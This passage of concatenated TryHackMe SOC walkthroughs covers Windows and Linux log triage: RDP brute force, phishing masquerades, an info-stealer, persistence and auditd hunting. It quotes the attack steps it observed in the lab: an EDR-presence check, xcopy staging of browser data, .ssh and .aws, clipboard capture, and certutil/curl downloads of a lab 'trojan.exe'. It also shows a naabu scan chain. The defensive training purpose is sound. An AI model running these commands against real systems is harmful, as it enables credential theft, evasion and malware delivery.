<img width="1366" height="647" alt="5 1" src="https://github.com/user-attachments/assets/b790c5b4-06fe-4cd5-bc16-13efac1ccab2" />

![Sysmon Event ID 3 network connection]
<img width="1366" height="647" alt="5 2" src="https://github.com/user-attachments/assets/e73da699-8ad4-4c0d-971f-9bb76d52e41c" />

![Sysmon Event ID 22 DNS queries]
<img width="1366" height="647" alt="5 3" src="https://github.com/user-attachments/assets/c32b3110-bf83-4994-8d4b-3045c9680d25" />

---

## 3. Local Accounts & PowerShell History Hunting
Enumerated local accounts and groups (`Get-LocalUser; Get-LocalGroup`), identifying enabled users `Administrator`, `thm.alex`, `thm.bob`, and `thm.charlie`.

Inspecting `ConsoleHost_history.txt` (under `AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine`, created `May 18, 2025`) revealed administrative/evasion commands, including:
* `Get-ComputerInfo`, `Get-Content notes.txt`, `rm notes.txt`
* `Enable-ScheduledTask -TaskName "Amazon EC2 Launch - Instance Initialization"`
* `Set-DnsClientServerAddress -InterfaceAlias "Ethernet 3" -ServerAddresses ("169.254.169.253")`

Finally, checking `C:\Users\thm.bob\Documents` surfaced `defender`, `network`, `shares`, `users`, and `flag` (`THM{it_was_me!}`).

![PowerShell Get-ChildItem]
<img width="1366" height="647" alt="6 1" src="https://github.com/user-attachments/assets/4c1fd2e8-a81a-4ecc-b9ad-649a79b64980" />

![Local users and groups]
<img width="1366" height="647" alt="6 2" src="https://github.com/user-attachments/assets/cd57a71b-51ea-4fe2-b859-d365ffa74300" />

![ConsoleHost_history contents]
<img width="1366" height="647" alt="6 3" src="https://github.com/user-attachments/assets/d805e0a4-ad40-42f0-8dc2-7730569d546d" />

![ConsoleHost_history properties]
<img width="1366" height="647" alt="6 4" src="https://github.com/user-attachments/assets/82df099e-0cdb-40fa-aceb-ff9c392af4fe" />

![thm.bob Documents flag]
<img width="1366" height="647" alt="6 5" src="https://github.com/user-attachments/assets/ac01c39f-5932-460c-9c83-ac8f5748d419" />

---

## 4. Room Completion
Completed all 8 tasks in **Windows Logging for SOC**, earning **128 points** and extending the streak to **147 days**.

![TryHackMe Windows Logging for SOC completed]
<img width="1366" height="647" alt="7" src="https://github.com/user-attachments/assets/30c06492-d2b4-4656-83e6-cbf7ae50c97d" />

---

## Key Takeaways & Defensive Recommendations
* **Alert on High-Signal Event IDs:** Correlate `4625` spikes, `4720` new service accounts, and `4732` changes to `Remote Desktop Users` or `Backup Operators`.
* **Enforce Application Allowlisting & Startup Monitoring:** Block unauthorized downloads (`Zone.Identifier` tracking) and monitor `Startup` folder modifications (`Sysmon 11`/`15`).
* **Hunt DNS & Egress Anomalies:** Flag newly registered/DGA-like TLDs (`.click`), non-standard C2 ports (`7777`), and tampering with DNS client settings or scheduled tasks.



# TryHackMe — Windows Threat Detection 1 Walkthrough

## Overview
Hands-on SOC investigation covering three Windows incident scenarios—**RDP brute-force & access**, **phishing & masquerading**, and **removable media (USB) malware execution**—using **Event Viewer** (`.evtx` Security and Sysmon logs) and **Windows File Explorer** artifact inspection.

* **Target Host:** `WIN-F89VT9IER10` (RDP case) / `THM-PC` (Phishing & USB cases)
* **External RDP Source:** `203.205.34.107` (workstation `DESKTOP-QNBC4UU`)
* **Room Completion:** 7 Tasks | 120 Points | 148-Day Streak
* **Tools Used:** Event Viewer, Windows File Explorer

---

## 1. RDP Case — Failed & Successful Logon Triage (`RDP-Security.evtx`)
Filtered `RDP-Security.evtx` (1,567 total events) in Event Viewer to separate brute-force noise from actual authentication:

* **Failed Logons (Event ID `4625`):** 1,559 Audit Failure events, including failed attempts against `ADMINISTRATOR` (`NULL SID`, *Unknown user name or bad password*) on `WIN-F89VT9IER10` (`5/20/2025 9:59:54 AM`)[cite: 97].
* **Successful Logons (Event ID `4624`):** 8 Audit Success events on `WIN-F89VT9IER10`, including connections from **`203.205.34.107`** (via `svchost.exe` and workstation **`DESKTOP-QNBC4UU`**)[cite: 98, 99].

![Event Viewer 4625 failed ADMINISTRATOR logon]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/525d2ba5-5244-466c-b9d3-fb4a1dbc5377" />

![Event Viewer 4624 source IP 203.205.34.107]
<img width="1366" height="647" alt="1 2" src="https://github.com/user-attachments/assets/a679cfc4-6137-48b4-9465-d0693ae97baf" />

![Event Viewer 4624 workstation DESKTOP-QNBC4UU]
<img width="1366" height="647" alt="1 3" src="https://github.com/user-attachments/assets/d0dc0542-66d6-4f1e-8186-6cdb31d4918b" />

---

## 2. Phishing Case — Masquerading, Shortcuts & Sysmon (`Phishing-Sysmon.evtx`)
### File & Shortcut Artifacts
* **Misleading Binary:** Executed `www.skype.com` in `Phishing Case 1`, printing a decoy browser message and `THM{misleading_extension}`[cite: 100].
* **Malicious Shortcut (`.lnk`):** `Official Website` shortcut (*Hurry up!*) pointed to `http://wp16.hqywlqpa.thm:8000/cgi-bin/f`[cite: 101].
* **Double Extension Payload:** `best-cat.jpg.exe` (8.00 MB) in `Phishing Case 3` masqueraded as an image[cite: 102].

### Sysmon Telemetry (`Phishing-Sysmon.evtx`, 48 events)
* **Event ID `11` / `15` (Archive Download):** `msedge.exe` downloaded `C:\Users\Administrator\Downloads\top-cats.zip:Zone.Identifier`[cite: 103].
* **Event ID `11` (Extraction):** `Explorer.EXE` dropped `C:\Users\Administrator\Pictures\best-cat.jpg.exe`[cite: 104].
* **Event ID `1` (Process Create):** `best-cat.jpg.exe` executed as `SYSTEM` (PID `5484`)[cite: 105].
* **Event ID `22` (DNS Query):** Queried **`rjj.store`** (`QueryStatus: 9003`)[cite: 106].

![Phishing Case 1 www.skype.com output]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/da8ff9cd-aa0f-4d77-aef2-9b53155f6f3e" />

![Official Website shortcut target]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/5cc274ec-54af-413e-b1fb-2470e6efe90b" />

![best-cat.jpg.exe properties]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/85537f4f-7d51-47fe-9a43-db687e5c701c" />

![Sysmon Event 11 top-cats.zip Zone.Identifier]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/aec4e1b6-827e-4b68-ab3e-81b0f6682e0e" />

![Sysmon Event 11 best-cat.jpg.exe created]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/6a6c6226-7c9d-4c69-a108-4cb45a0ce7e9" />

![Sysmon Event 1 best-cat.jpg.exe PID 5484]
<img width="1366" height="647" alt="3 3" src="https://github.com/user-attachments/assets/4f5154f6-a58d-4d30-838d-e44cab0b8493" />

![Sysmon Event 22 DNS query rjj.store]
<img width="1366" height="647" alt="3 4" src="https://github.com/user-attachments/assets/8db49146-7f79-4871-b0c2-e0a8a971c2e6" />

---

## 3. USB Case — Removable Media Execution (`USB-Sysmon.evtx`)
Inspected `USB-Sysmon.evtx` (39 events) to trace malware launched from a removable drive:

* **Event ID `1` (Process Create):** Executed `"E:\Open Sandisk 4GB USB.exe"` (`CurrentDirectory: E:\`, `LogonId: 0x2700821`)[cite: 107].
* **Event ID `11` (File Create):** Dropped secondary payload **`C:\Users\Public\Documents\winupdate.exe`** (PID `1108`)[cite: 108].

![USB-Sysmon Event 1 Open Sandisk 4GB USB.exe]
<img width="1366" height="647" alt="4 1" src="https://github.com/user-attachments/assets/997da629-64fa-48c6-8b47-2a03b7312c8e" />

![USB-Sysmon Event 11 winupdate.exe]
<img width="1366" height="647" alt="4 2" src="https://github.com/user-attachments/assets/9dd857e9-87de-4559-a6cc-97265516ca99" />

---

## 4. Room Completion
Completed all 7 tasks in **Windows Threat Detection 1**, earning **120 points** and reaching a **148-day streak**[cite: 109].

![TryHackMe Windows Threat Detection 1 completed]
<img width="1366" height="647" alt="5" src="https://github.com/user-attachments/assets/ce05b6a1-d478-4180-bd42-802d0098243e" />

---

## Key Takeaways & Defensive Recommendations
* **Harden RDP Exposure:** Restrict RDP behind VPN/allowlists, enforce NLA/MFA, and alert on high-volume `4625` failures followed by `4624` successes from external IPs[cite: 97, 98, 99].
* **Block Deceptive File Types & Egress:** Enable file-extension visibility, monitor `.lnk` targets and `Zone.Identifier` streams, and block execution from removable drives (`E:\`) and `Users\Public`[cite: 100, 101, 102, 103, 107, 108].
* **Correlate Sysmon Chains:** Pair `11`/`15` file-creation events with `1` process launches and `22` DNS queries to catch staging early[cite: 103, 104, 105, 106, 108].



# TryHackMe — Windows Threat Detection 2 Walkthrough

## Overview
Hands-on SOC investigation on **`THM-DFIR-VM-2`** (Windows Server 2019 Datacenter, AWS EC2) covering local account auditing, Sysmon telemetry analysis, phishing/discovery triage, credential and SSH key exposure, info-stealer staging and exfiltration hunting, and LOLBin/HTTP download detection[cite: 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125].

* **Host Investigated:** `THM-DFIR-VM-2` (`thm-dfir-vm-2\administrator`)[cite: 111, 112]
* **Observed Malware / Artifacts:** `invoice.pdf.exe`, `stealer.exe`, `staging_58f1` / `staging_58f1.zip`[cite: 112, 119, 120]
* **Observed External / Exfil Indicators:** `exfil.beecz.cafe` (`QueryStatus: 9003`), `collecteddata-storage-2025.s3.amazonaws.com`, `http://appsforfree.thm/trojan.exe`[cite: 116, 122, 123, 124]
* **Room Completion:** 7 Tasks | 128 Points | 148-Day Streak[cite: 125]
* **Tools Used:** Command Prompt, Event Viewer, PowerShell ISE (`Get-WinEvent`), Google Chrome, File Explorer[cite: 110, 111, 114, 117, 118]

---

## 1. Account Auditing & Native Binaries
Started with host account and Sysmon process-creation checks:

* Ran `net user administrator` in Command Prompt to confirm the built-in `Administrator` account is active, part of `Administrators`, and last logged on `12/27/2026 7:24:28 AM`[cite: 110].
* Filtered `Microsoft-Windows-Sysmon/Operational` (Event ID `1`, 1,131 events in the initial view) in Event Viewer to inspect `C:\Windows\System32\net1.exe` (PID `4340`)[cite: 111].

![net user administrator output]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/b82800af-3be6-40b2-9044-7d9a6e0fe4ab" />

![Sysmon Event 1 net1.exe]
<img width="1366" height="647" alt="1 2" src="https://github.com/user-attachments/assets/c2e0561d-4a76-4b0c-881d-b6e3d3818e70" />

---

## 2. Phishing Discovery & Exfil Recon (`invoice.pdf.exe`)
Executed and correlated `invoice.pdf.exe` (`Desktop\Practice\Task 3\invoice.pdf.exe`), which simulated user/host/AV discovery and exfiltration[cite: 112, 113, 114, 115, 116]:

* **Event ID `1` (`whoami`):** Logged `whoami` execution from `Task 3\`[cite: 113].
* **EDR Check Commands (`cmd.exe` / `findstr.exe`):** `Get-WinEvent` queries showed `cmd /c "tasklist /v | findstr MsSense.exe || echo No MS Defender EDR"` spawned by `invoice.pdf.exe` (PID `5536`)[cite: 114, 115].
* **Event ID `22` (DNS Query):** Queried **`exfil.beecz.cafe`** (`QueryStatus: 9003`, PID `5536`)[cite: 116].

![invoice.pdf.exe discovery output]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/433f9862-722a-4700-96d1-61012407a67e" />

![Sysmon Event 1 whoami]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/a87e3286-ba32-4299-8da4-559deeeed10a" />

![Sysmon Event 1 findstr MsSense.exe]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/5622808e-205b-42a1-9a34-6a38f26b3dfa" />

![Sysmon Event 1 cmd.exe parent invoice.pdf.exe]
<img width="1366" height="647" alt="2 4" src="https://github.com/user-attachments/assets/5d0e1fc5-9f40-482c-9202-48172926985c" />

![Sysmon Event 22 DNS query exfil.beecz.cafe]
<img width="1366" height="647" alt="2 5" src="https://github.com/user-attachments/assets/89243809-6f62-4901-854b-0b561510974d" />
---

## 3. Credential & Sensitive Key Exposure
Audited stored browser credentials and local key material:

* **Chrome Password Manager:** Found saved credentials for `www.facebook.com` (`thm-superstar15930@gmail.com`)[cite: 117].
* **SSH Key Material:** Located `thm-access-database.key` and `thm-access-database.pub` in `C:\Users\Administrator\.ssh`[cite: 118].

![Chrome Password Manager entry]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/834cdb51-0461-46e3-b97b-309cec426aec" />

![SSH key properties in .ssh]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/51bee82e-1b33-461f-8769-86fafa62b2d3" />

---

## 4. Info-Stealer Staging & Exfiltration Hunting (`stealer.exe`)
Used PowerShell ISE and `Get-WinEvent` against `Microsoft-Windows-Sysmon/Operational` to trace `stealer.exe` (PID `6948`) and its child staging commands[cite: 119, 120, 121, 122]:

* **Archive Creation (Event ID `1`):** `powershell.exe` (PID `1716`) ran `Compress-Archive -Force -Path $env:Temp\staging_58f1 -DestinationPath$env:Temp\staging_58f1.zip`[cite: 119].
* **Child Staging Commands:** Correlated via `ProcessGuid` / `ParentProcessGuid`, showing `xcopy` sweeps targeting Chrome `User Data\Default`, `Downloads` (`.xlsx`, `.pdf`, `.docx`), `Desktop` (`.xlsx`, `.pdf`, `.docx`), `.ssh`, `.aws`, and `Get-Clipboard > $env:Temp\staging_58f1\clipboard.txt`[cite: 120, 121].
* **Network & DNS Correlation (Events `3` & `22`):** Surfaced `play.googleapis.com`, `wpad`, `exfil.beecz.cafe`, `collecteddata-storage-2025.s3.amazonaws.com`, and internal EC2 endpoints (`THM-DFIR-VM-2.ap-south-1.compute.internal`)[cite: 122].

![Sysmon Event 1 Compress-Archive staging_58f1]
<img width="1366" height="647" alt="4 1" src="https://github.com/user-attachments/assets/d1feece9-ef01-4431-877e-49054c5317b4" />

![PowerShell stealer child command hunting]
<img width="1366" height="647" alt="4 2" src="https://github.com/user-attachments/assets/ca45dd8e-b563-4c2c-adf7-2cd55aa23ebf" />

![PowerShell stealer script view]
<img width="1366" height="647" alt="4 3" src="https://github.com/user-attachments/assets/017fd240-9a9a-4ec7-a15c-90a01b41ccee" />

![Sysmon Event 3 and 22 exfil correlation]
<img width="1366" height="647" alt="4 4" src="https://github.com/user-attachments/assets/5452b3f6-82fd-4cb1-b6a0-83a0b33e0583" />

---

## 5. Browser vs. CLI / LOLBin Downloads & Completion
Compared downloading `http://appsforfree.thm/trojan.exe` across multiple clients[cite: 123, 124]:

* **Chrome Browser:** Returned `THM{just_use_web_browser}`[cite: 123].
* **`curl.exe`:** Returned `THM{curl_is_cool}`[cite: 124].
* **`certutil.exe -urlcache -f`:** LOLBin download/hex dump showed `THM{abusing_certutil}`[cite: 124].
* **`Invoke-WebRequest`:** Returned `200 OK` with `THM{power_of_powershell}`[cite: 124].

Completed all 7 tasks in **Windows Threat Detection 2**, earning **128 points** and reaching a **148-day streak**[cite: 125].

![Chrome trojan.exe response]
<img width="1366" height="647" alt="5 1" src="https://github.com/user-attachments/assets/e203e194-0c19-4096-8735-cc20f9a7561c" />

![curl, certutil, and Invoke-WebRequest outputs]
<img width="1366" height="647" alt="5 2" src="https://github.com/user-attachments/assets/7b64f309-35af-4e3c-9309-b29b022951b6" />

![TryHackMe Windows Threat Detection 2 completed]
<img width="1366" height="647" alt="6" src="https://github.com/user-attachments/assets/106d108a-71e2-4bcc-ab3b-a96cbb80f843" />

---

## Key Takeaways & Defensive Recommendations
* **Alert on Staging & Collection Chains:** Monitor `Compress-Archive`, `xcopy` sweeps into `%TEMP%`, and access to `.ssh`, `.aws`, and browser credential stores[cite: 117, 118, 119, 120, 121].
* **Harden LOLBins & Egress:** Restrict `certutil.exe` network downloads, monitor `Invoke-WebRequest` / `curl` from script hosts, and alert on DNS queries to suspicious S3 buckets or newly observed exfil domains[cite: 122, 124].
* **Protect Local Secrets:** Move secrets out of plaintext browser managers and audit `.ssh` permissions regularly[cite: 117, 118].



# TryHackMe — Windows Threat Detection 3 Walkthrough

## Overview
Hands-on SOC investigation on **`THM-DFIR-VM-3`** covering phishing archive/DNS triage, account creation and privilege escalation, service/scheduled-task/parent-process persistence, Startup folder and Run-key hunting, and post-reboot verification using **Event Viewer** and **PowerShell ISE (`Get-WinEvent`)**.

* **Host Investigated:** `THM-DFIR-VM-3` (`THM-DFIR-VM-3\Administrator`)
* **Observed Artifacts & Persistence:** `URGENT!.zip` / `URGENT!.lnk`, `update.exe`, `support`, `Data Protection Service` (`nessie.exe`), `\AmazonSync`, `troy.exe`, `odin.cmd`, `kitten.exe` (`HKU\...\Run\Basket`)
* **Observed External Infrastructure:** `route.m365officesync.workers.dev` (`QueryStatus: 9003`)
* **Room Completion:** 7 Tasks | 112 Points | 149-Day Streak
* **Tools Used:** Event Viewer, PowerShell ISE (`Get-WinEvent`), Remote Desktop Connection

---

## 1. Phishing Archive & DNS Triage (`Sysmon.evtx`)
Inspected `Sysmon.evtx` (23 events) in Event Viewer and correlated via PowerShell ISE XML `EventData` parsing:

* **Event ID `15` (Zone.Identifier):** `Explorer.EXE` created `C:\Users\Administrator\Downloads\URGENT!\URGENT!.lnk:Zone.Identifier` with `ReferrerUrl=C:\Users\Administrator\Downloads\URGENT!.zip`.
* **Event ID `22` (DNS Query):** `C:\Users\Administrator\AppData\Roaming\update.exe` (PID `4340`) queried **`route.m365officesync.workers.dev`** (`QueryStatus: 9003`).

![Sysmon Event 15 URGENT!.lnk Zone.Identifier]
<img width="1366" height="768" alt="1 1" src="https://github.com/user-attachments/assets/ca88793f-2cff-487a-b792-f74ddab386bb" />

![Sysmon Event 22 update.exe DNS query]
<img width="1366" height="768" alt="1 2" src="https://github.com/user-attachments/assets/18e1e4ea-83a3-46b0-9285-b146afa2b461" />

![PowerShell Get-WinEvent XML DNS check]
<img width="1366" height="768" alt="1 3" src="https://github.com/user-attachments/assets/c23ddbe7-a34c-4f24-be38-585216c81631" />

---

## 2. Account Creation & Privilege Escalation (`Task 3\Security.evtx`)
Reviewed `Task 3\Security.evtx` (31 events) for unauthorized access and backdoor accounts:

* **Event ID `4625` (Failed Logons):** 6 Audit Failure events (Logon Type `3`, `NULL SID`).
* **Event ID `4720` (Account Created):** `Administrator` created **`THM-DFIR-VM-3\support`** (`7/2/2025 9:01:38 PM`).
* **Event ID `4732` (Group Addition):** Added `THM-DFIR-VM-3\support` to **`BUILTIN\Administrators`** (`7/2/2025 9:02:29 PM`).

![Security 4625 failed network logons]
<img width="1366" height="768" alt="2 1" src="https://github.com/user-attachments/assets/798b8e1d-4bd4-416b-a4cf-b139b529e87a" />

![Security 4720 support account created]
<img width="1366" height="768" alt="2 2" src="https://github.com/user-attachments/assets/6d3fabae-590b-433f-919f-0cf623579c0b" />

![Security 4732 support added to Administrators]
<img width="1366" height="768" alt="2 3" src="https://github.com/user-attachments/assets/c819ace9-6863-4fea-9bf9-43554bee560a" />

---

## 3. Services, Scheduled Tasks & Parent Spoofing (`Task 4\Security (All Time).evtx`)
Audited `Task 4\Security (All Time).evtx` (20 events) and validated parent-commandline checks:

* **Event ID `4697` (Service Installed):** `Data Protection Service` pointing to `C:\Windows\Help\nessie.exe`.
* **Event ID `4698` (Scheduled Task):** `\AmazonSync` configured with a `BootTrigger`.
* **Parent Commandline Check:** Running `C:\Program Files\Common Files\troy.exe` with `"C:\Windows\System32\svchost.exe -k netsvcs -p -s Schedule"` returned `THM{c2_is_on_schedule!}`.

![Security 4697 Data Protection Service]
<img width="1366" height="768" alt="3 1" src="https://github.com/user-attachments/assets/298add6c-4d96-4731-af77-833ab0ba2404" />

![Security 4698 AmazonSync scheduled task]
<img width="1366" height="768" alt="3 2" src="https://github.com/user-attachments/assets/d9ea77be-4e65-4c0f-bda1-11c6654683c3" />

![troy.exe parent commandline flag]
<img width="1366" height="768" alt="3 3" src="https://github.com/user-attachments/assets/03c459a8-0a02-4a26-b293-d0bd09b6dd6a" />

---

## 4. Post-Reboot Persistence Hunting (`Sysmon (After Reboot)` & `Task 5`)
Investigated post-reboot telemetry (69 events) and Startup/Registry persistence:

* **Event ID `1` (Process Create):** Confirmed `ParentImage: C:\Windows\explorer.exe` (PID `4312`).
* **Startup Folder Persistence:** Found `odin.cmd` (392 bytes) in `AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`.
* **Registry Run Key (Event ID `13`, `T1060,RunKey`):** `reg.exe` (PID `5200`) set `HKU\S-1-5-21-1966530601-3185510712-10604624-500\Software\Microsoft\Windows\CurrentVersion\Run\Basket` to `C:\Users\Public\kitten.exe`.
* **Validation:** Running `C:\Users\Public\kitten.exe` with `Basket` returned `THM{persisting_in_basket!}`.

![Sysmon After Reboot Event 1 explorer.exe]
<img width="1366" height="768" alt="4 1" src="https://github.com/user-attachments/assets/af6e893b-f589-4dcb-bb27-2ff8572dc2e4" />

![Startup folder odin.cmd]
<img width="1366" height="768" alt="4 2" src="https://github.com/user-attachments/assets/cbc7d4ef-55ad-45af-8e3b-7eba8515addf" />

![Sysmon Event 13 Run key Basket]
<img width="1366" height="768" alt="4 3" src="https://github.com/user-attachments/assets/1e6efd70-5417-4950-840d-c0447246ff0f" />

![kitten.exe Run key validation flag]
<img width="1366" height="768" alt="4 4" src="https://github.com/user-attachments/assets/1cd60cc7-2597-4f6e-9b2a-f84422bdc7b1" />

---

## 5. Room Completion
Completed all 7 tasks in **Windows Threat Detection 3**, earning **112 points** and reaching a **149-day streak**.

![TryHackMe Windows Threat Detection 3 completed]
<img width="1366" height="647" alt="5" src="https://github.com/user-attachments/assets/55c19dc4-95b5-4aee-a019-87b68a6d1bd8" />

---

## Key Takeaways & Defensive Recommendations
* **Alert on Identity & Group Escalation:** Immediately investigate `4720` account creation followed by `4732` additions to `Administrators`, especially alongside `4625` bursts.
* **Monitor Persistence Surfaces:** Track `4697` services, `4698` scheduled tasks, `Startup` scripts, and `Sysmon 13` `Run`/`RunOnce` registry modifications.
* **Correlate LNK & DNS Chains:** Pair `Zone.Identifier` (`15`) and `AppData\Roaming` binaries with `22` DNS queries to worker/CDN-hosted C2 domains.



# TryHackMe — Linux Logging for SOC Walkthrough

## Overview
Hands-on SOC investigation on **`thm-vm`** exploring Linux logging fundamentals, `/var/log/syslog`, `/var/log/auth.log`, shell history, package installation records (`/var/log/dpkg.log`), and **auditd** telemetry (`/var/log/audit/audit.log` via `ausearch` and `grep`) to reconstruct suspicious SSH activity, privilege escalation, secret access, and network-scanner deployment.

* **Host Investigated:** `thm-vm` (`ubuntu` / `root`)
* **Suspicious Activity:** SSH brute-force attempts from `10.14.94.82`, account `xerxes` added to `sudo`, unauthorized read of `/secret.thm`, and `naabu` port-scanner deployment against `192.168.50.0/24`
* **Room Completion:** 7 Tasks | 88 Points | 151-Day Streak
* **Tools Used:** `cat`, `grep`, `ls`, `history`, `ausearch`, `auditd`[cite: 94, 95, 96, 103, 104, 105, 106, 107, 109, 111, 112, 113]

---

## 1. `/var/log/` & System Logs (`syslog`)
Enumerated the `/var/log/` directory and inspected system events in `/var/log/syslog`:

* **Cron & System Services:** Filtered `CRON` jobs (`debian-sa1`, `run-parts --report /etc/cron.hourly`) and checked `amazon-ssm-agent` errors.
* **Cross-Log Search:** Ran `grep -R -E "auth|login|session" /var/log`, surfacing package/session entries in `/var/log/dist-upgrade/apt-term.log`.
* **Time Sync & Kernel Security:** Located `systemd-timesyncd` contacting `185.125.190.58:123` (`ntp.ubuntu.com`) and confirmed Yama LSM initialization (`Yama: becoming mindful.`)[cite: 94, 95, 96, 97, 98, 99, 100].

![syslog head output]
<img width="1366" height="647" alt="1 1" src="https://github.com/user-attachments/assets/9d9e9275-a8c8-4408-b6bd-3ea03fdc7c80" />

![syslog grep CRON]
<img width="1366" height="647" alt="1 2" src="https://github.com/user-attachments/assets/74801c80-ac21-44bd-a4b9-6a3bb71c7a8b" />

![ls -l /var/log/]
<img width="1366" height="647" alt="1 3" src="https://github.com/user-attachments/assets/eddf799c-a364-4697-bd59-6c6631c9e96f" />

![Recursive grep command]
<img width="1366" height="647" alt="1 4" src="https://github.com/user-attachments/assets/0fd9ec19-cdc9-4e40-98ed-c84dd60d5dba" />

![Recursive grep apt-term.log hits]
<img width="1366" height="647" alt="1 5" src="https://github.com/user-attachments/assets/905be679-868a-4452-9ecf-1015a1d419e7" />

![syslog timesync ntp.ubuntu.com]
<img width="1366" height="647" alt="1 6" src="https://github.com/user-attachments/assets/e5f896a2-e352-4985-812b-97ed6eae494e" />

![syslog yama becoming mindful]
<img width="1366" height="647" alt="1 7" src="https://github.com/user-attachments/assets/ae3a5ff6-36c5-4301-a669-a9bc9621be88" />

---

## 2. Authentication, SSH & Account Management (`auth.log`)
Filtered `/var/log/auth.log` to trace session lifecycles, SSH access, privilege escalation, and `sudo` usage:

* **Sessions & SSH Brute-Force:** Reviewed `session opened`/`closed` entries and `sshd` events—identifying failed password attempts from **`10.14.94.82`** targeting `root`, `admin`, and `support`, alongside accepted key/password logins.
* **Account Creation & Escalation:** Found `useradd` creating **`xerxes`** (`UID=1001`, `GID=1001`, `/bin/sh`) and `usermod` adding `xerxes` to the **`sudo`** group.
* **`sudo` Commands:** Extracted `COMMAND=` lines showing repeated `/usr/bin/su` invocations and `/usr/bin/apt install zip unzip`[cite: 101, 102, 103, 104].

![auth.log session opened and closed]
<img width="1366" height="647" alt="2 1" src="https://github.com/user-attachments/assets/3d938222-f0d4-4937-bf02-c4db8144007d" />

![auth.log sshd accepted and failed]
<img width="1366" height="647" alt="2 2" src="https://github.com/user-attachments/assets/6a566081-ce5f-42de-a1a6-092552ad6cae" />

![auth.log useradd and usermod xerxes]
<img width="1366" height="647" alt="2 3" src="https://github.com/user-attachments/assets/ae3fed4b-beee-445b-b453-d031b37e64b8" />

![auth.log sudo COMMAND entries]
<img width="1366" height="647" alt="2 4" src="https://github.com/user-attachments/assets/42fc54eb-eb64-44da-8137-f55804ebda92" />

---

## 3. Shell History & Package Logs (`dpkg.log`)
* **Command History:** Inspected `/home/ubuntu/.bash_history` and `history`, revealing `sudo su`, `sudo apt install zip unzip`, `echo "THM{note_to_remember}" >> notes.txt`, `apt install auditd`, and edits to `/etc/audit/rules.d/audit.rules`[cite: 105].
* **Package Version:** Filtered `/var/log/dpkg.log` for `unzip`, confirming version **`6.0-28ubuntu4.1`** was installed on `2025-08-12 16:41:25`[cite: 106].

![bash_history and history output]
<img width="1366" height="647" alt="3 1" src="https://github.com/user-attachments/assets/5f1bfabf-be7f-47b8-97c5-e128d4d0a87d" />

![dpkg.log unzip version]
<img width="1366" height="647" alt="3 2" src="https://github.com/user-attachments/assets/3643ecd7-827c-4f1b-b9a0-d17ca8f0c6fd" />

---

## 4. `auditd` Investigation (`ausearch` & `/var/log/audit/audit.log`)
Queried custom `auditd` rule keys (`proc_wget`, `file_sshconf`, `file_thmsecret`) and raw audit logs to reconstruct post-compromise activity:

| Audit Key / Search | Findings |
| :--- | :--- |
| `ausearch -i -k proc_wget` | Benign `motd.ubuntu.com` checks plus download of **`naabu_2.3.5_linux_amd64.zip`** to `/tmp/naabu.zip` (`2025-08-13 18:29:14`) |
| `ausearch -i -k file_sshconf` | Rule registration (`op=add_rule`) for `file_sshconf` via `auditctl` |
| `ausearch -i -k file_thmsecret` | `cat /secret.thm` executed by `auid=ubuntu` (`uid=root`, `tty=pts1`) at **`08/13/25 18:36:54`** |
| `grep -i naabu /var/log/audit/audit.log` | Full chain: `wget` → `unzip naabu.zip` → `chmod +x naabu` → `./naabu -host 192.168.50.0/24 -top-ports 100`[cite: 107, 108, 109, 110, 111, 112] |

![ausearch proc_wget]
<img width="1366" height="647" alt="4 1" src="https://github.com/user-attachments/assets/9929c053-0acd-4228-8291-4e77ae5d25c3" />

![ausearch file_sshconf]
<img width="1366" height="647" alt="4 2" src="https://github.com/user-attachments/assets/d6d33cbf-9b21-4fb7-a2ea-062727ab1fe1" />

![ausearch file_thmsecret]
<img width="1366" height="647" alt="4 3" src="https://github.com/user-attachments/assets/609896d8-57b9-4341-a2f7-76aa3187f5cc" />

![ausearch proc_wget view]
<img width="1366" height="647" alt="4 4" src="https://github.com/user-attachments/assets/5e132d54-b524-46d5-a1f4-70ba0c7ac461" />

![ausearch proc_wget naabu download]
<img width="1366" height="647" alt="4 5" src="https://github.com/user-attachments/assets/be37accf-3650-4e51-b573-7c3f7cfba897" />

![audit.log naabu scan command]
<img width="1366" height="647" alt="4 6" src="https://github.com/user-attachments/assets/8c3a7d8a-4b8a-43cb-be64-1165433bfa16" />

---

## 5. Room Completion
Completed all 7 tasks in **Linux Logging for SOC**, earning **88 points** and extending the streak to **151 days**[cite: 113].

![TryHackMe Linux Logging for SOC completed]
<img width="1366" height="647" alt="5" src="https://github.com/user-attachments/assets/ea665fe7-d56f-4537-9a4d-8cc79becc716" />

---

## Key Takeaways & Defensive Recommendations
* **Alert on SSH & Privilege Changes:** Monitor `auth.log` for repeated `Failed password` bursts from single IPs, unexpected `useradd`/`usermod` additions to `sudo`, and repeated `sudo su` escalations[cite: 102, 103, 104].
* **Correlate `auditd` Rules:** Track execution of downloaders (`wget`/`curl`), access to sensitive files (`/secret.thm`, `sshd_config`), and staging/scanning tools dropped in `/tmp`[cite: 107, 108, 109, 111, 112].
* **Preserve Shell & Package Visibility:** Centralize logs off-host so attackers cannot clear `.bash_history`, `auth.log`, or `dpkg.log` to hide tool installation[cite: 105, 106].



# TryHackMe — Linux Threat Detection 1 Walkthrough

## Overview
Hands-on SOC investigation on **`thm-vm`** covering SSH authentication auditing in `/var/log/auth.log`, web command-injection triage in `/var/log/nginx/access.log`, source-code review of `/opt/trypingme/main.py`, and process-tree reconstruction using **auditd** (`ausearch`).

* **Host Investigated:** `thm-vm` (`ubuntu` / `root`)
* **Notable Indicators:** Failed SSH attempts starting from `197.39.195.136`, root password login from `91.224.92.79`, command-injection payloads on `/ping?host=` from `10.14.105.255` (including a reverse shell attempt to `10.14.105.255:1337`)
* **Room Completion:** 7 Tasks | 96 Points | 152-Day Streak
